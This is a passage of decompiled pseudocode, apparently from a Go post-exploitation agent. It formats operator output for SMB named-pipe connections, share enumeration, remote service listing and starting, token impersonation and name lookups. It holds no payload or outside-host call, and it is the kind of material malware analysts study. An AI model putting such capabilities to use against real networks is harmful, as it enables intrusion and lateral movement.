            *((_QWORD *)&v2357 + 1) = &sProcessorRevis;
            v296 = runtime.convTstring(v2214[26], v2214[27]);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v296;
            v2539 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2540 = runtime.concatstring2(0, v2287, v2035, v2539._0, v2539._1);
            v2287 = v2540._0;
            v2035 = v2540._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &off_9113F0;
            v2541 = runtime.concatstring2(0, "Windows ", 8, v2214[28], v2214[29]);
            v297 = runtime.convTstring(v2541._0, v2541._1);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v297;
            v2542 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2543 = runtime.concatstring2(0, v2287, v2035, v2542._0, v2542._1);
            v1744 = (const char *)v2543._0;
            a2 = v2543._1;
          }
          else
          {
            a2 = 18;
            v1744 = "[*] System Info:\n\n";
          }
          goto LABEL_1277;
        case 19772LL:
          if ( a7 > 1 )
          {
            v2354 = runtime.concatstring2(0, "[*] Connected to SMB named pipe: ", 33, a6, a7);
            runtime.deferreturn(v2354._0, v2354._1, v275, v276, v277, v278, v279, v280, v281);
            result._1 = v2354._1;
            result._0 = v2354._0;
            return result;
          }
          goto LABEL_1046;
        case 21321LL:
          if ( a7 > 1 )
          {
            v3388 = strings.Split(a6, a7, unk_90EFF0, 1);
            LODWORD(a2) = v3388._1;
            if ( (__int64)v3388._1 >= 2 )
            {
              v1893 = v3388._1;
              v2188 = v3388._0;
              v1925 = ii;
              v2502 = runtime.concatstring3(
                        v2091,
                        "[*] Enumerating shares on '",
                        27,
                        *(_QWORD *)v3388._0,
                        *(_QWORD *)(v3388._0 + 8LL),
                        "':\n\n",
                        4);
              v1753 = v2502._0;
              a2 = v2502._1;
              a8 = *(_BYTE **)(v2188 + 24);
              if ( a8 == (_BYTE *)&unk_2 )
              {
                v1843 = v2502._1;
                v2122 = v2502._0;
                a6 = *(_QWORD *)(v2188 + 16);
                if ( *(_WORD *)a6 == 16705 )
                {
                  *(_QWORD *)&v2359 = &RTYPE_string;
                  *((_QWORD *)&v2359 + 1) = &off_911930;
                  *(_QWORD *)&v2360 = &RTYPE_string;
                  *((_QWORD *)&v2360 + 1) = &sDescription_0;
                  *(_QWORD *)&v2361 = &RTYPE_string;
                  *((_QWORD *)&v2361 + 1) = &off_911940;
                  v2505 = fmt.Sprintf("%-20s %-25s %s", 14, &v2359, 3, 3);
                  v2506 = runtime.concatstring3(
                            0,
                            v2122,
                            v1843,
                            v2505._0,
                            v2505._1,
                            "\n====================================================================================\n",
                            86);
                  v1753 = v2506._0;
                  a2 = v2506._1;
                  v2122 = v2506._0;
                  v1843 = v2506._1;
                  v273 = v2188 + (((2 - v1925) >> 63) & 0x20);
                  v2188 = v273;
                  a6 = v1893 - 2;
                  v1893 -= 2;
                  v274 = 0;
                  k = nullptr;
                  a4 = 0;
                  while ( v274 < a6 )
                  {
                    v2275 = (const char *)a4;
                    v2023 = k;
                    v1964 = v274;
                    v3389 = strings.Split(
                              *(_QWORD *)(16 * v274 + v273),
                              *(_QWORD *)(16 * v274 + v273 + 8),
                              &unk_84BFBA,
                              1);
                    v2147 = (_QWORD *)v3389._0;
                    if ( (__int64)v3389._1 >= 3 )
                    {
                      v2359 = 0;
                      v2360 = 0;
                      v2361 = 0;
                      v1518 = runtime.convTstring(*(_QWORD *)v3389._0, *(_QWORD *)(v3389._0 + 8LL));
                      *(_QWORD *)&v2359 = &RTYPE_string;
                      *((_QWORD *)&v2359 + 1) = v1518;
                      v1519 = runtime.convTstring(v2147[2], v2147[3]);
                      *(_QWORD *)&v2360 = &RTYPE_string;
                      *((_QWORD *)&v2360 + 1) = v1519;
                      v1520 = runtime.convTstring(v2147[4], v2147[5]);
                      *(_QWORD *)&v2361 = &RTYPE_string;
                      *((_QWORD *)&v2361 + 1) = v1520;
                      v3139 = fmt.Sprintf("%-20s %-25s %s\n", 15, &v2359, 3, 3);
                      v3140 = runtime.concatstring2(0, v2275, v2023, v3139._0, v3139._1);
                      v1515 = v3140._0;
                      v1514 = (const char *)v3140._1;
                    }
                    else if ( (__int64)v3389._1 >= 2 )
                    {
                      v2357 = 0;
                      v2358 = 0;
                      v1516 = runtime.convTstring(*(_QWORD *)v3389._0, *(_QWORD *)(v3389._0 + 8LL));
                      *(_QWORD *)&v2357 = &RTYPE_string;
                      *((_QWORD *)&v2357 + 1) = v1516;
                      v1517 = runtime.convTstring(v2147[2], v2147[3]);
                      *(_QWORD *)&v2358 = &RTYPE_string;
                      *((_QWORD *)&v2358 + 1) = v1517;
                      v3137 = fmt.Sprintf("%-20s %-25s\n", 12, &v2357, 2, 2);
                      v3138 = runtime.concatstring2(0, v2275, v2023, v3137._0, v3137._1);
                      v1515 = v3138._0;
                      v1514 = (const char *)v3138._1;
                    }
                    else
                    {
                      v1514 = v2023;
                      v1515 = (__int64)v2275;
                    }
                    v274 = v1964 + 1;
                    v273 = v2188;
                    a6 = v1893;
                    k = v1514;
                    a4 = v1515;
                    v1753 = v2122;
                    a2 = v1843;
                  }
                  ii = (__int64)k;
                  v272 = (const char *)a4;
                }
                else if ( *(_WORD *)a6 == 16961 )
                {
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &off_911930;
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = &sDescription_0;
                  v2503 = fmt.Sprintf("%-20s %-25s", 11, &v2357, 2, 2);
                  v2504 = runtime.concatstring3(
                            0,
                            v2122,
                            v1843,
                            v2503._0,
                            v2503._1,
                            "\n====================================\n",
                            38);
                  v1753 = v2504._0;
                  a2 = v2504._1;
                  v2122 = v2504._0;
                  v1843 = v2504._1;
                  v270 = 0;
                  v271 = 0;
                  k = nullptr;
                  while ( 1 )
                  {
                    LODWORD(a6) = v1893;
                    if ( v1893 <= v270 )
                      break;
                    v2023 = (const char *)v271;
                    v2275 = k;
                    v1963 = v270;
                    v3390 = strings.Split(
                              *(_QWORD *)(16 * v270 + v2188),
                              *(_QWORD *)(16 * v270 + v2188 + 8),
                              &unk_84BFBA,
                              1);
                    if ( (__int64)v3390._1 >= 2 )
                    {
                      v2146 = v3390._0;
                      v2357 = 0;
                      v2358 = 0;
                      v1523 = runtime.convTstring(*(_QWORD *)v3390._0, *(_QWORD *)(v3390._0 + 8LL));
                      *(_QWORD *)&v2357 = &RTYPE_string;
                      *((_QWORD *)&v2357 + 1) = v1523;
                      v1524 = runtime.convTstring(*(_QWORD *)(v2146 + 16), *(_QWORD *)(v2146 + 24));
                      *(_QWORD *)&v2358 = &RTYPE_string;
                      *((_QWORD *)&v2358 + 1) = v1524;
                      v3141 = fmt.Sprintf("%-20s %-25s\n", 12, &v2357, 2, 2);
                      v3142 = runtime.concatstring2(0, v2275, v2023, v3141._0, v3141._1);
                      v1522 = (const char *)v3142._0;
                      v1521 = (const char *)v3142._1;
                    }
                    else
                    {
                      v1521 = v2023;
                      v1522 = v2275;
                    }
                    v270 = v1963 + 1;
                    v271 = (__int64)v1521;
                    k = v1522;
                    v1753 = v2122;
                    a2 = v1843;
                  }
                  ii = v271;
                  v272 = k;
                }
                else
                {
                  ii = 0;
                  v272 = nullptr;
                }
              }
              else
              {
                ii = 0;
                v272 = nullptr;
              }
              if ( ii != 0 )
              {
                v2354 = runtime.concatstring2(0, v1753, a2, v272, ii);
                runtime.deferreturn(v2354._0, v2354._1, v1507, v1508, v1509, v1510, v1511, v1512, v1513);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
            }
          }
          goto LABEL_1046;
        case 22068LL:
          if ( a7 > 1 )
          {
            v3382 = strings.Split(a6, a7, &unk_910A68, 1);
            LODWORD(a2) = v3382._1;
            if ( (__int64)v3382._1 >= 2 )
            {
              v2184 = v3382._0;
              v2357 = 0;
              v2358 = 0;
              v310 = runtime.convTstring(*(_QWORD *)v3382._0, *(_QWORD *)(v3382._0 + 8LL));
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = v310;
              v311 = runtime.convTstring(*(_QWORD *)(v2184 + 16), *(_QWORD *)(v2184 + 24));
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v311;
              v2354 = fmt.Sprintf("[*] Service '%s' started on host '%s'", 37, &v2357, 2, 2);
              runtime.deferreturn(v2354._0, v2354._1, v312, v313, v314, v315, v316, v317, v318);
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            }
          }
          goto LABEL_1046;
        case 22264LL:
          if ( a7 <= 1 )
            goto LABEL_1046;
LABEL_342:
          v2354 = runtime.concatstring3(0, "[*] Impersonated '", 18, a6, a7, &unk_910A60, 1);
          runtime.deferreturn(v2354._0, v2354._1, v319, v320, v321, v322, v323, v324, v325);
          result._1 = v2354._1;
          result._0 = v2354._0;
          return result;
        case 22438LL:
          if ( a7 > 1 )
          {
            v3383 = strings.Split(a6, a7, &unk_910A68, 1);
            LODWORD(a2) = v3383._1;
            if ( (__int64)v3383._1 >= 2 )
            {
              v2177 = v3383._0;
              v2357 = 0;
              v2358 = 0;
              v301 = runtime.convTstring(*(_QWORD *)v3383._0, *(_QWORD *)(v3383._0 + 8LL));
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = v301;
              v302 = runtime.convTstring(*(_QWORD *)(v2177 + 16), *(_QWORD *)(v2177 + 24));
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v302;
              v2354 = fmt.Sprintf("[*] Lookup: '%s' => %s", 22, &v2357, 2, 2);
              runtime.deferreturn(v2354._0, v2354._1, v303, v304, v305, v306, v307, v308, v309);
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            }
          }
          goto LABEL_1046;
        case 22708LL:
          if ( a7 <= 1 )
            goto LABEL_1046;
          v3384 = strings.Split(a6, a7, unk_90EFF0, 1);
          if ( v3384._1 == 0 )
            runtime.panicIndex(0, 0, 0);
          k = *(const char **)v3384._0;
          v2245 = *(const char **)v3384._0;
          a6 = *(_QWORD *)(v3384._0 + 8LL);
          v1988 = a6;
          v299 = v3384._0 + (((1 - v298) >> 63) & 0x10);
          v2199 = v299;
          a7 = v3384._1 - 1LL;
          v1900 = v3384._1 - 1LL;
          v300 = 0;
          ii = 0;
          a2 = 0;
          while ( 1 )
          {
            v2028 = ii;
            v2280 = a2;
            if ( v300 >= a7 )
            {
              if ( ii > 1 )
              {
                v3112 = strings.ToUpper(k);
                v2354 = runtime.concatstring4(
                          0,
                          "[*] Services installed on '",
                          27,
                          v3112._0,
                          v3112._1,
                          "':\n\n",
                          4,
                          v2280,
                          v2028);
                runtime.deferreturn(v2354._0, v2354._1, v1495, v1496, v1497, v1498, v1499, v1500, v1501);
                result._1 = v2354._1;
                result._0 = v2354._0;
                return result;
              }
              goto LABEL_1046;
            }
            v1967 = v300;
            v3385 = strings.Split(*(_QWORD *)(16 * v300 + v299), *(_QWORD *)(16 * v300 + v299 + 8), &unk_84BFBA, 1);
            if ( (__int64)v3385._1 < 7 )
            {
              v1479 = v2028;
              v1480 = v2280;
              goto LABEL_1908;
            }
            v1874 = v3385._1;
            v2160 = (_QWORD *)v3385._0;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sServiceName;
            v1481 = runtime.convTstring(*(_QWORD *)v3385._0, *(_QWORD *)(v3385._0 + 8LL));
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v1481;
            v3059 = fmt.Sprintf("[+] %-30s: %s\n", 14, &v2357, 2, 2);
            v3060 = runtime.concatstring2(0, v2280, v2028, v3059._0, v3059._1);
            v2280 = v3060._0;
            v2028 = v3060._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sDisplayName;
            v1482 = runtime.convTstring(v2160[2], v2160[3]);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v1482;
            v3061 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v3062 = runtime.concatstring2(0, v2280, v2028, v3061._0, v3061._1);
            v2280 = v3062._0;
            v2028 = v3062._1;
            if ( v2160[5] != 1 )
              break;
            v1483 = (_BYTE *)v2160[4];
            switch ( *v1483 )
            {
              case '1':
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &sServiceState;
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = &sServiceStopped;
                v3075 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                v3076 = runtime.concatstring2(0, v2280, v2028, v3075._0, v3075._1);
                v1774 = v3076._0;
                v1775 = v3076._1;
                break;
              case '2':
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &sServiceState;
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = &sServiceStartPe;
                v3073 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                v3074 = runtime.concatstring2(0, v2280, v2028, v3073._0, v3073._1);
                v1774 = v3074._0;
                v1775 = v3074._1;
                break;
              case '3':
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &sServiceState;
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = &sServiceStopPen;
                v3071 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                v3072 = runtime.concatstring2(0, v2280, v2028, v3071._0, v3071._1);
                v1774 = v3072._0;
                v1775 = v3072._1;
                break;
              case '4':
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &sServiceState;
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = &sServiceRunning;
                v3069 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                v3070 = runtime.concatstring2(0, v2280, v2028, v3069._0, v3069._1);
                v1774 = v3070._0;
                v1775 = v3070._1;
                break;
              case '5':
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &sServiceState;
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = &sServiceContinu;
                v3067 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                v3068 = runtime.concatstring2(0, v2280, v2028, v3067._0, v3067._1);
                v1774 = v3068._0;
                v1775 = v3068._1;
                break;
              case '6':
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &sServiceState;
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = &sServicePausePe;
                v3065 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                v3066 = runtime.concatstring2(0, v2280, v2028, v3065._0, v3065._1);
                v1774 = v3066._0;
                v1775 = v3066._1;
                break;
              case '7':
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &sServiceState;
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = &sServicePaused;
                v3063 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                v3064 = runtime.concatstring2(0, v2280, v2028, v3063._0, v3063._1);
                v1774 = v3064._0;
                v1775 = v3064._1;
                break;
              default:
                goto LABEL_1927;
            }
LABEL_1928:
            v2028 = v1775;
            v2280 = v1774;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sServicePath;
            v1485 = runtime.convTstring(v2160[6], v2160[7]);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v1485;
            v3079 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v3080 = runtime.concatstring2(0, v2280, v2028, v3079._0, v3079._1);
            v2280 = v3080._0;
            v2028 = v3080._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sServiceUser;
            v1486 = runtime.convTstring(v2160[8], v2160[9]);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v1486;
            v3081 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v3082 = runtime.concatstring2(0, v2280, v2028, v3081._0, v3081._1);
            v2280 = v3082._0;
            v2028 = v3082._1;
            v1487 = v2160[11];
            v1488 = (_BYTE *)v2160[10];
            switch ( v1487 )
            {
              case 1LL:
                if ( *v1488 == 49 )
                {
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &sServiceType;
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = &sServiceKernelD;
                  v3085 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                  v3086 = runtime.concatstring2(0, v2280, v2028, v3085._0, v3085._1);
                  v1776 = v3086._0;
                  v1777 = v3086._1;
                  goto LABEL_1946;
                }
                if ( *v1488 == 50 )
                {
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &sServiceType;
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = &sServiceFileSys;
                  v3083 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                  v3084 = runtime.concatstring2(0, v2280, v2028, v3083._0, v3083._1);
                  v1776 = v3084._0;
                  v1777 = v3084._1;
                  goto LABEL_1946;
                }
                goto LABEL_1945;
              case 2LL:
                if ( *(_WORD *)v1488 == 13873 )
                {
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &sServiceType;
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = &sServiceWin32Ow;
                  v3089 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                  v3090 = runtime.concatstring2(0, v2280, v2028, v3089._0, v3089._1);
                  v1776 = v3090._0;
                  v1777 = v3090._1;
                  goto LABEL_1946;
                }
                if ( *(_WORD *)v1488 == 12851 )
                {
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &sServiceType;
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = &sServiceWin32Sh;
                  v3087 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                  v3088 = runtime.concatstring2(0, v2280, v2028, v3087._0, v3087._1);
                  v1776 = v3088._0;
                  v1777 = v3088._1;
                  goto LABEL_1946;
                }
                goto LABEL_1945;
              case 3LL:
                if ( *(_WORD *)v1488 == 13618 && v1488[2] == 54 )
                {
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &sServiceType;
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = &sServiceInterac;
                  v3091 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                  v3092 = runtime.concatstring2(0, v2280, v2028, v3091._0, v3091._1);
                  v1776 = v3092._0;
                  v1777 = v3092._1;
                  goto LABEL_1946;
                }
                if ( *(_WORD *)v1488 == 12850 && v1488[2] == 52 )
                {
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &sServiceType;
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = &sUserShareProce;
                  v3093 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                  v3094 = runtime.concatstring2(0, v2280, v2028, v3093._0, v3093._1);
                  v1776 = v3094._0;
                  v1777 = v3094._1;
                }
                else
                {
LABEL_1945:
                  v2358 = 0;
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &sServiceType;
                  v1489 = runtime.convTstring(v2160[10], v2160[11]);
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = v1489;
                  v3095 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                  v3096 = runtime.concatstring2(0, v2280, v2028, v3095._0, v3095._1);
                  v1776 = v3096._0;
                  v1777 = v3096._1;
                }
LABEL_1946:
                v2280 = v1776;
                v2028 = v1777;
                if ( v2160[13] != 1 )
                  goto LABEL_1957;
                v1490 = (_BYTE *)v2160[12];
                switch ( *v1490 )
                {
                  case '0':
                    *(_QWORD *)&v2357 = &RTYPE_string;
                    *((_QWORD *)&v2357 + 1) = &sServiceStartTy;
                    *(_QWORD *)&v2358 = &RTYPE_string;
                    *((_QWORD *)&v2358 + 1) = &sServiceBootSta;
                    v3105 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                    v3106 = runtime.concatstring2(0, v2280, v2028, v3105._0, v3105._1);
                    v1778 = (uint8 *)v3106._0;
                    v1779 = v3106._1;
                    break;
                  case '1':
                    *(_QWORD *)&v2357 = &RTYPE_string;
                    *((_QWORD *)&v2357 + 1) = &sServiceStartTy;
                    *(_QWORD *)&v2358 = &RTYPE_string;
                    *((_QWORD *)&v2358 + 1) = &sServiceSystemS;
                    v3103 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                    v3104 = runtime.concatstring2(0, v2280, v2028, v3103._0, v3103._1);
                    v1778 = (uint8 *)v3104._0;
                    v1779 = v3104._1;
                    break;
                  case '2':
                    *(_QWORD *)&v2357 = &RTYPE_string;
                    *((_QWORD *)&v2357 + 1) = &sServiceStartTy;
                    *(_QWORD *)&v2358 = &RTYPE_string;
                    *((_QWORD *)&v2358 + 1) = &sServiceAutoSta;
                    v3101 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                    v3102 = runtime.concatstring2(0, v2280, v2028, v3101._0, v3101._1);
                    v1778 = (uint8 *)v3102._0;
                    v1779 = v3102._1;
                    break;
                  case '3':
                    *(_QWORD *)&v2357 = &RTYPE_string;
                    *((_QWORD *)&v2357 + 1) = &sServiceStartTy;
                    *(_QWORD *)&v2358 = &RTYPE_string;
                    *((_QWORD *)&v2358 + 1) = &sServiceDemandS;
                    v3099 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                    v3100 = runtime.concatstring2(0, v2280, v2028, v3099._0, v3099._1);
                    v1778 = (uint8 *)v3100._0;
                    v1779 = v3100._1;
                    break;
                  case '4':
                    *(_QWORD *)&v2357 = &RTYPE_string;
                    *((_QWORD *)&v2357 + 1) = &sServiceStartTy;
                    *(_QWORD *)&v2358 = &RTYPE_string;
                    *((_QWORD *)&v2358 + 1) = &sServiceDisable;
                    v3097 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                    v3098 = runtime.concatstring2(0, v2280, v2028, v3097._0, v3097._1);
                    v1778 = (uint8 *)v3098._0;
                    v1779 = v3098._1;
                    break;
                  default:
LABEL_1957:
                    v2358 = 0;
                    *(_QWORD *)&v2357 = &RTYPE_string;
                    *((_QWORD *)&v2357 + 1) = &sServiceStartTy;
                    v1491 = runtime.convTstring(v2160[12], v2160[13]);
                    *(_QWORD *)&v2358 = &RTYPE_string;
                    *((_QWORD *)&v2358 + 1) = v1491;
                    v3107 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                    v3108 = runtime.concatstring2(0, v2280, v2028, v3107._0, v3107._1);
                    v1778 = (uint8 *)v3108._0;
                    v1779 = v3108._1;
                    break;
                }
                if ( v1874 >= 8 && (__int64)v2160[15] > 1 )
                {
                  v2086 = v1779;
                  str = v1778;
                  v2358 = 0;
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &sServiceDescrip;
                  v1492 = runtime.convTstring(v2160[14], v2160[15]);
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = v1492;
                  v3109 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                  v3110 = runtime.concatstring2(0, str, v2086, v3109._0, v3109._1);
                  v1778 = (uint8 *)v3110._0;
                  v1779 = v3110._1;
                  if ( v1874 >= 9 )
                  {
                    v1493 = v1874 - 8;
                    v1860 = v1874 - 8;
                    v1494 = 0;
                    while ( v1494 < v1493 )
                    {
                      v2348 = (const char *)v1778;
                      len = v1779;
                      v1945 = v1494;
                      v3386 = strings.Split(v2160[2 * v1494 + 16], v2160[2 * v1494 + 17], &unk_910A68, 1);
                      if ( v3386._1 != 3 )
                      {
                        v1779 = len;
                        v1778 = (uint8 *)v2348;
                        goto LABEL_1966;
                      }
                      v2313 = (_QWORD *)v3386._0;
                      if ( *(_QWORD *)(v3386._0 + 8LL) == 1 )
                      {
                        if ( **(_BYTE **)v3386._0 == 49 )
                        {
                          *(_QWORD *)&v2357 = &RTYPE_string;
                          *((_QWORD *)&v2357 + 1) = &sTriggerAction;
                          *(_QWORD *)&v2358 = &RTYPE_string;
                          *((_QWORD *)&v2358 + 1) = &sServiceTrigger_3;
                          v3115 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                          v3116 = runtime.concatstring2(0, v2348, len, v3115._0, v3115._1);
                          v1780 = v3116._0;
                          v1781 = v3116._1;
                          goto LABEL_1976;
                        }
                        if ( **(_BYTE **)v3386._0 == 50 )
                        {
                          *(_QWORD *)&v2357 = &RTYPE_string;
                          *((_QWORD *)&v2357 + 1) = &sTriggerAction;
                          *(_QWORD *)&v2358 = &RTYPE_string;
                          *((_QWORD *)&v2358 + 1) = &sServiceTrigger_2;
                          v3113 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                          v3114 = runtime.concatstring2(0, v2348, len, v3113._0, v3113._1);
                          v1780 = v3114._0;
                          v1781 = v3114._1;
                          goto LABEL_1976;
                        }
                      }
                      v2358 = 0;
                      *(_QWORD *)&v2357 = &RTYPE_string;
                      *((_QWORD *)&v2357 + 1) = &sTriggerAction;
                      v1502 = runtime.convTstring(*(_QWORD *)v3386._0, *(_QWORD *)(v3386._0 + 8LL));
                      *(_QWORD *)&v2358 = &RTYPE_string;
                      *((_QWORD *)&v2358 + 1) = v1502;
                      v3117 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                      v3118 = runtime.concatstring2(0, v2348, len, v3117._0, v3117._1);
                      v1780 = v3118._0;
                      v1781 = v3118._1;
LABEL_1976:
                      v2028 = v1781;
                      v2280 = v1780;
                      v1503 = v2313[3];
                      v1504 = (_WORD *)v2313[2];
                      if ( v1503 != 1 )
                        goto LABEL_1989;
                      switch ( *(_BYTE *)v1504 )
                      {
                        case '1':
                          *(_QWORD *)&v2357 = &RTYPE_string;
                          *((_QWORD *)&v2357 + 1) = &sTriggerType;
                          *(_QWORD *)&v2358 = &RTYPE_string;
                          *((_QWORD *)&v2358 + 1) = &sServiceTrigger_7;
                          v3129 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                          v3130 = runtime.concatstring2(0, v2280, v2028, v3129._0, v3129._1);
                          v1782 = v3130._0;
                          v1783 = v3130._1;
                          break;
                        case '2':
                          *(_QWORD *)&v2357 = &RTYPE_string;
                          *((_QWORD *)&v2357 + 1) = &sTriggerType;
                          *(_QWORD *)&v2358 = &RTYPE_string;
                          *((_QWORD *)&v2358 + 1) = &sServiceTrigger_6;
                          v3127 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                          v3128 = runtime.concatstring2(0, v2280, v2028, v3127._0, v3127._1);
                          v1782 = v3128._0;
                          v1783 = v3128._1;
                          break;
                        case '3':
                          *(_QWORD *)&v2357 = &RTYPE_string;
                          *((_QWORD *)&v2357 + 1) = &sTriggerType;
                          *(_QWORD *)&v2358 = &RTYPE_string;
                          *((_QWORD *)&v2358 + 1) = &sServiceTrigger_0;
                          v3125 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                          v3126 = runtime.concatstring2(0, v2280, v2028, v3125._0, v3125._1);
                          v1782 = v3126._0;
                          v1783 = v3126._1;
                          break;
                        case '4':
                          *(_QWORD *)&v2357 = &RTYPE_string;
                          *((_QWORD *)&v2357 + 1) = &sTriggerType;
                          *(_QWORD *)&v2358 = &RTYPE_string;
                          *((_QWORD *)&v2358 + 1) = &sServiceTrigger_5;
                          v3123 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                          v3124 = runtime.concatstring2(0, v2280, v2028, v3123._0, v3123._1);
                          v1782 = v3124._0;
                          v1783 = v3124._1;
                          break;
                        case '5':
                          *(_QWORD *)&v2357 = &RTYPE_string;
                          *((_QWORD *)&v2357 + 1) = &sTriggerType;
                          *(_QWORD *)&v2358 = &RTYPE_string;
                          *((_QWORD *)&v2358 + 1) = &sServiceTrigger_1;
                          v3121 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                          v3122 = runtime.concatstring2(0, v2280, v2028, v3121._0, v3121._1);
                          v1782 = v3122._0;
                          v1783 = v3122._1;
                          break;
                        case '6':
                          *(_QWORD *)&v2357 = &RTYPE_string;
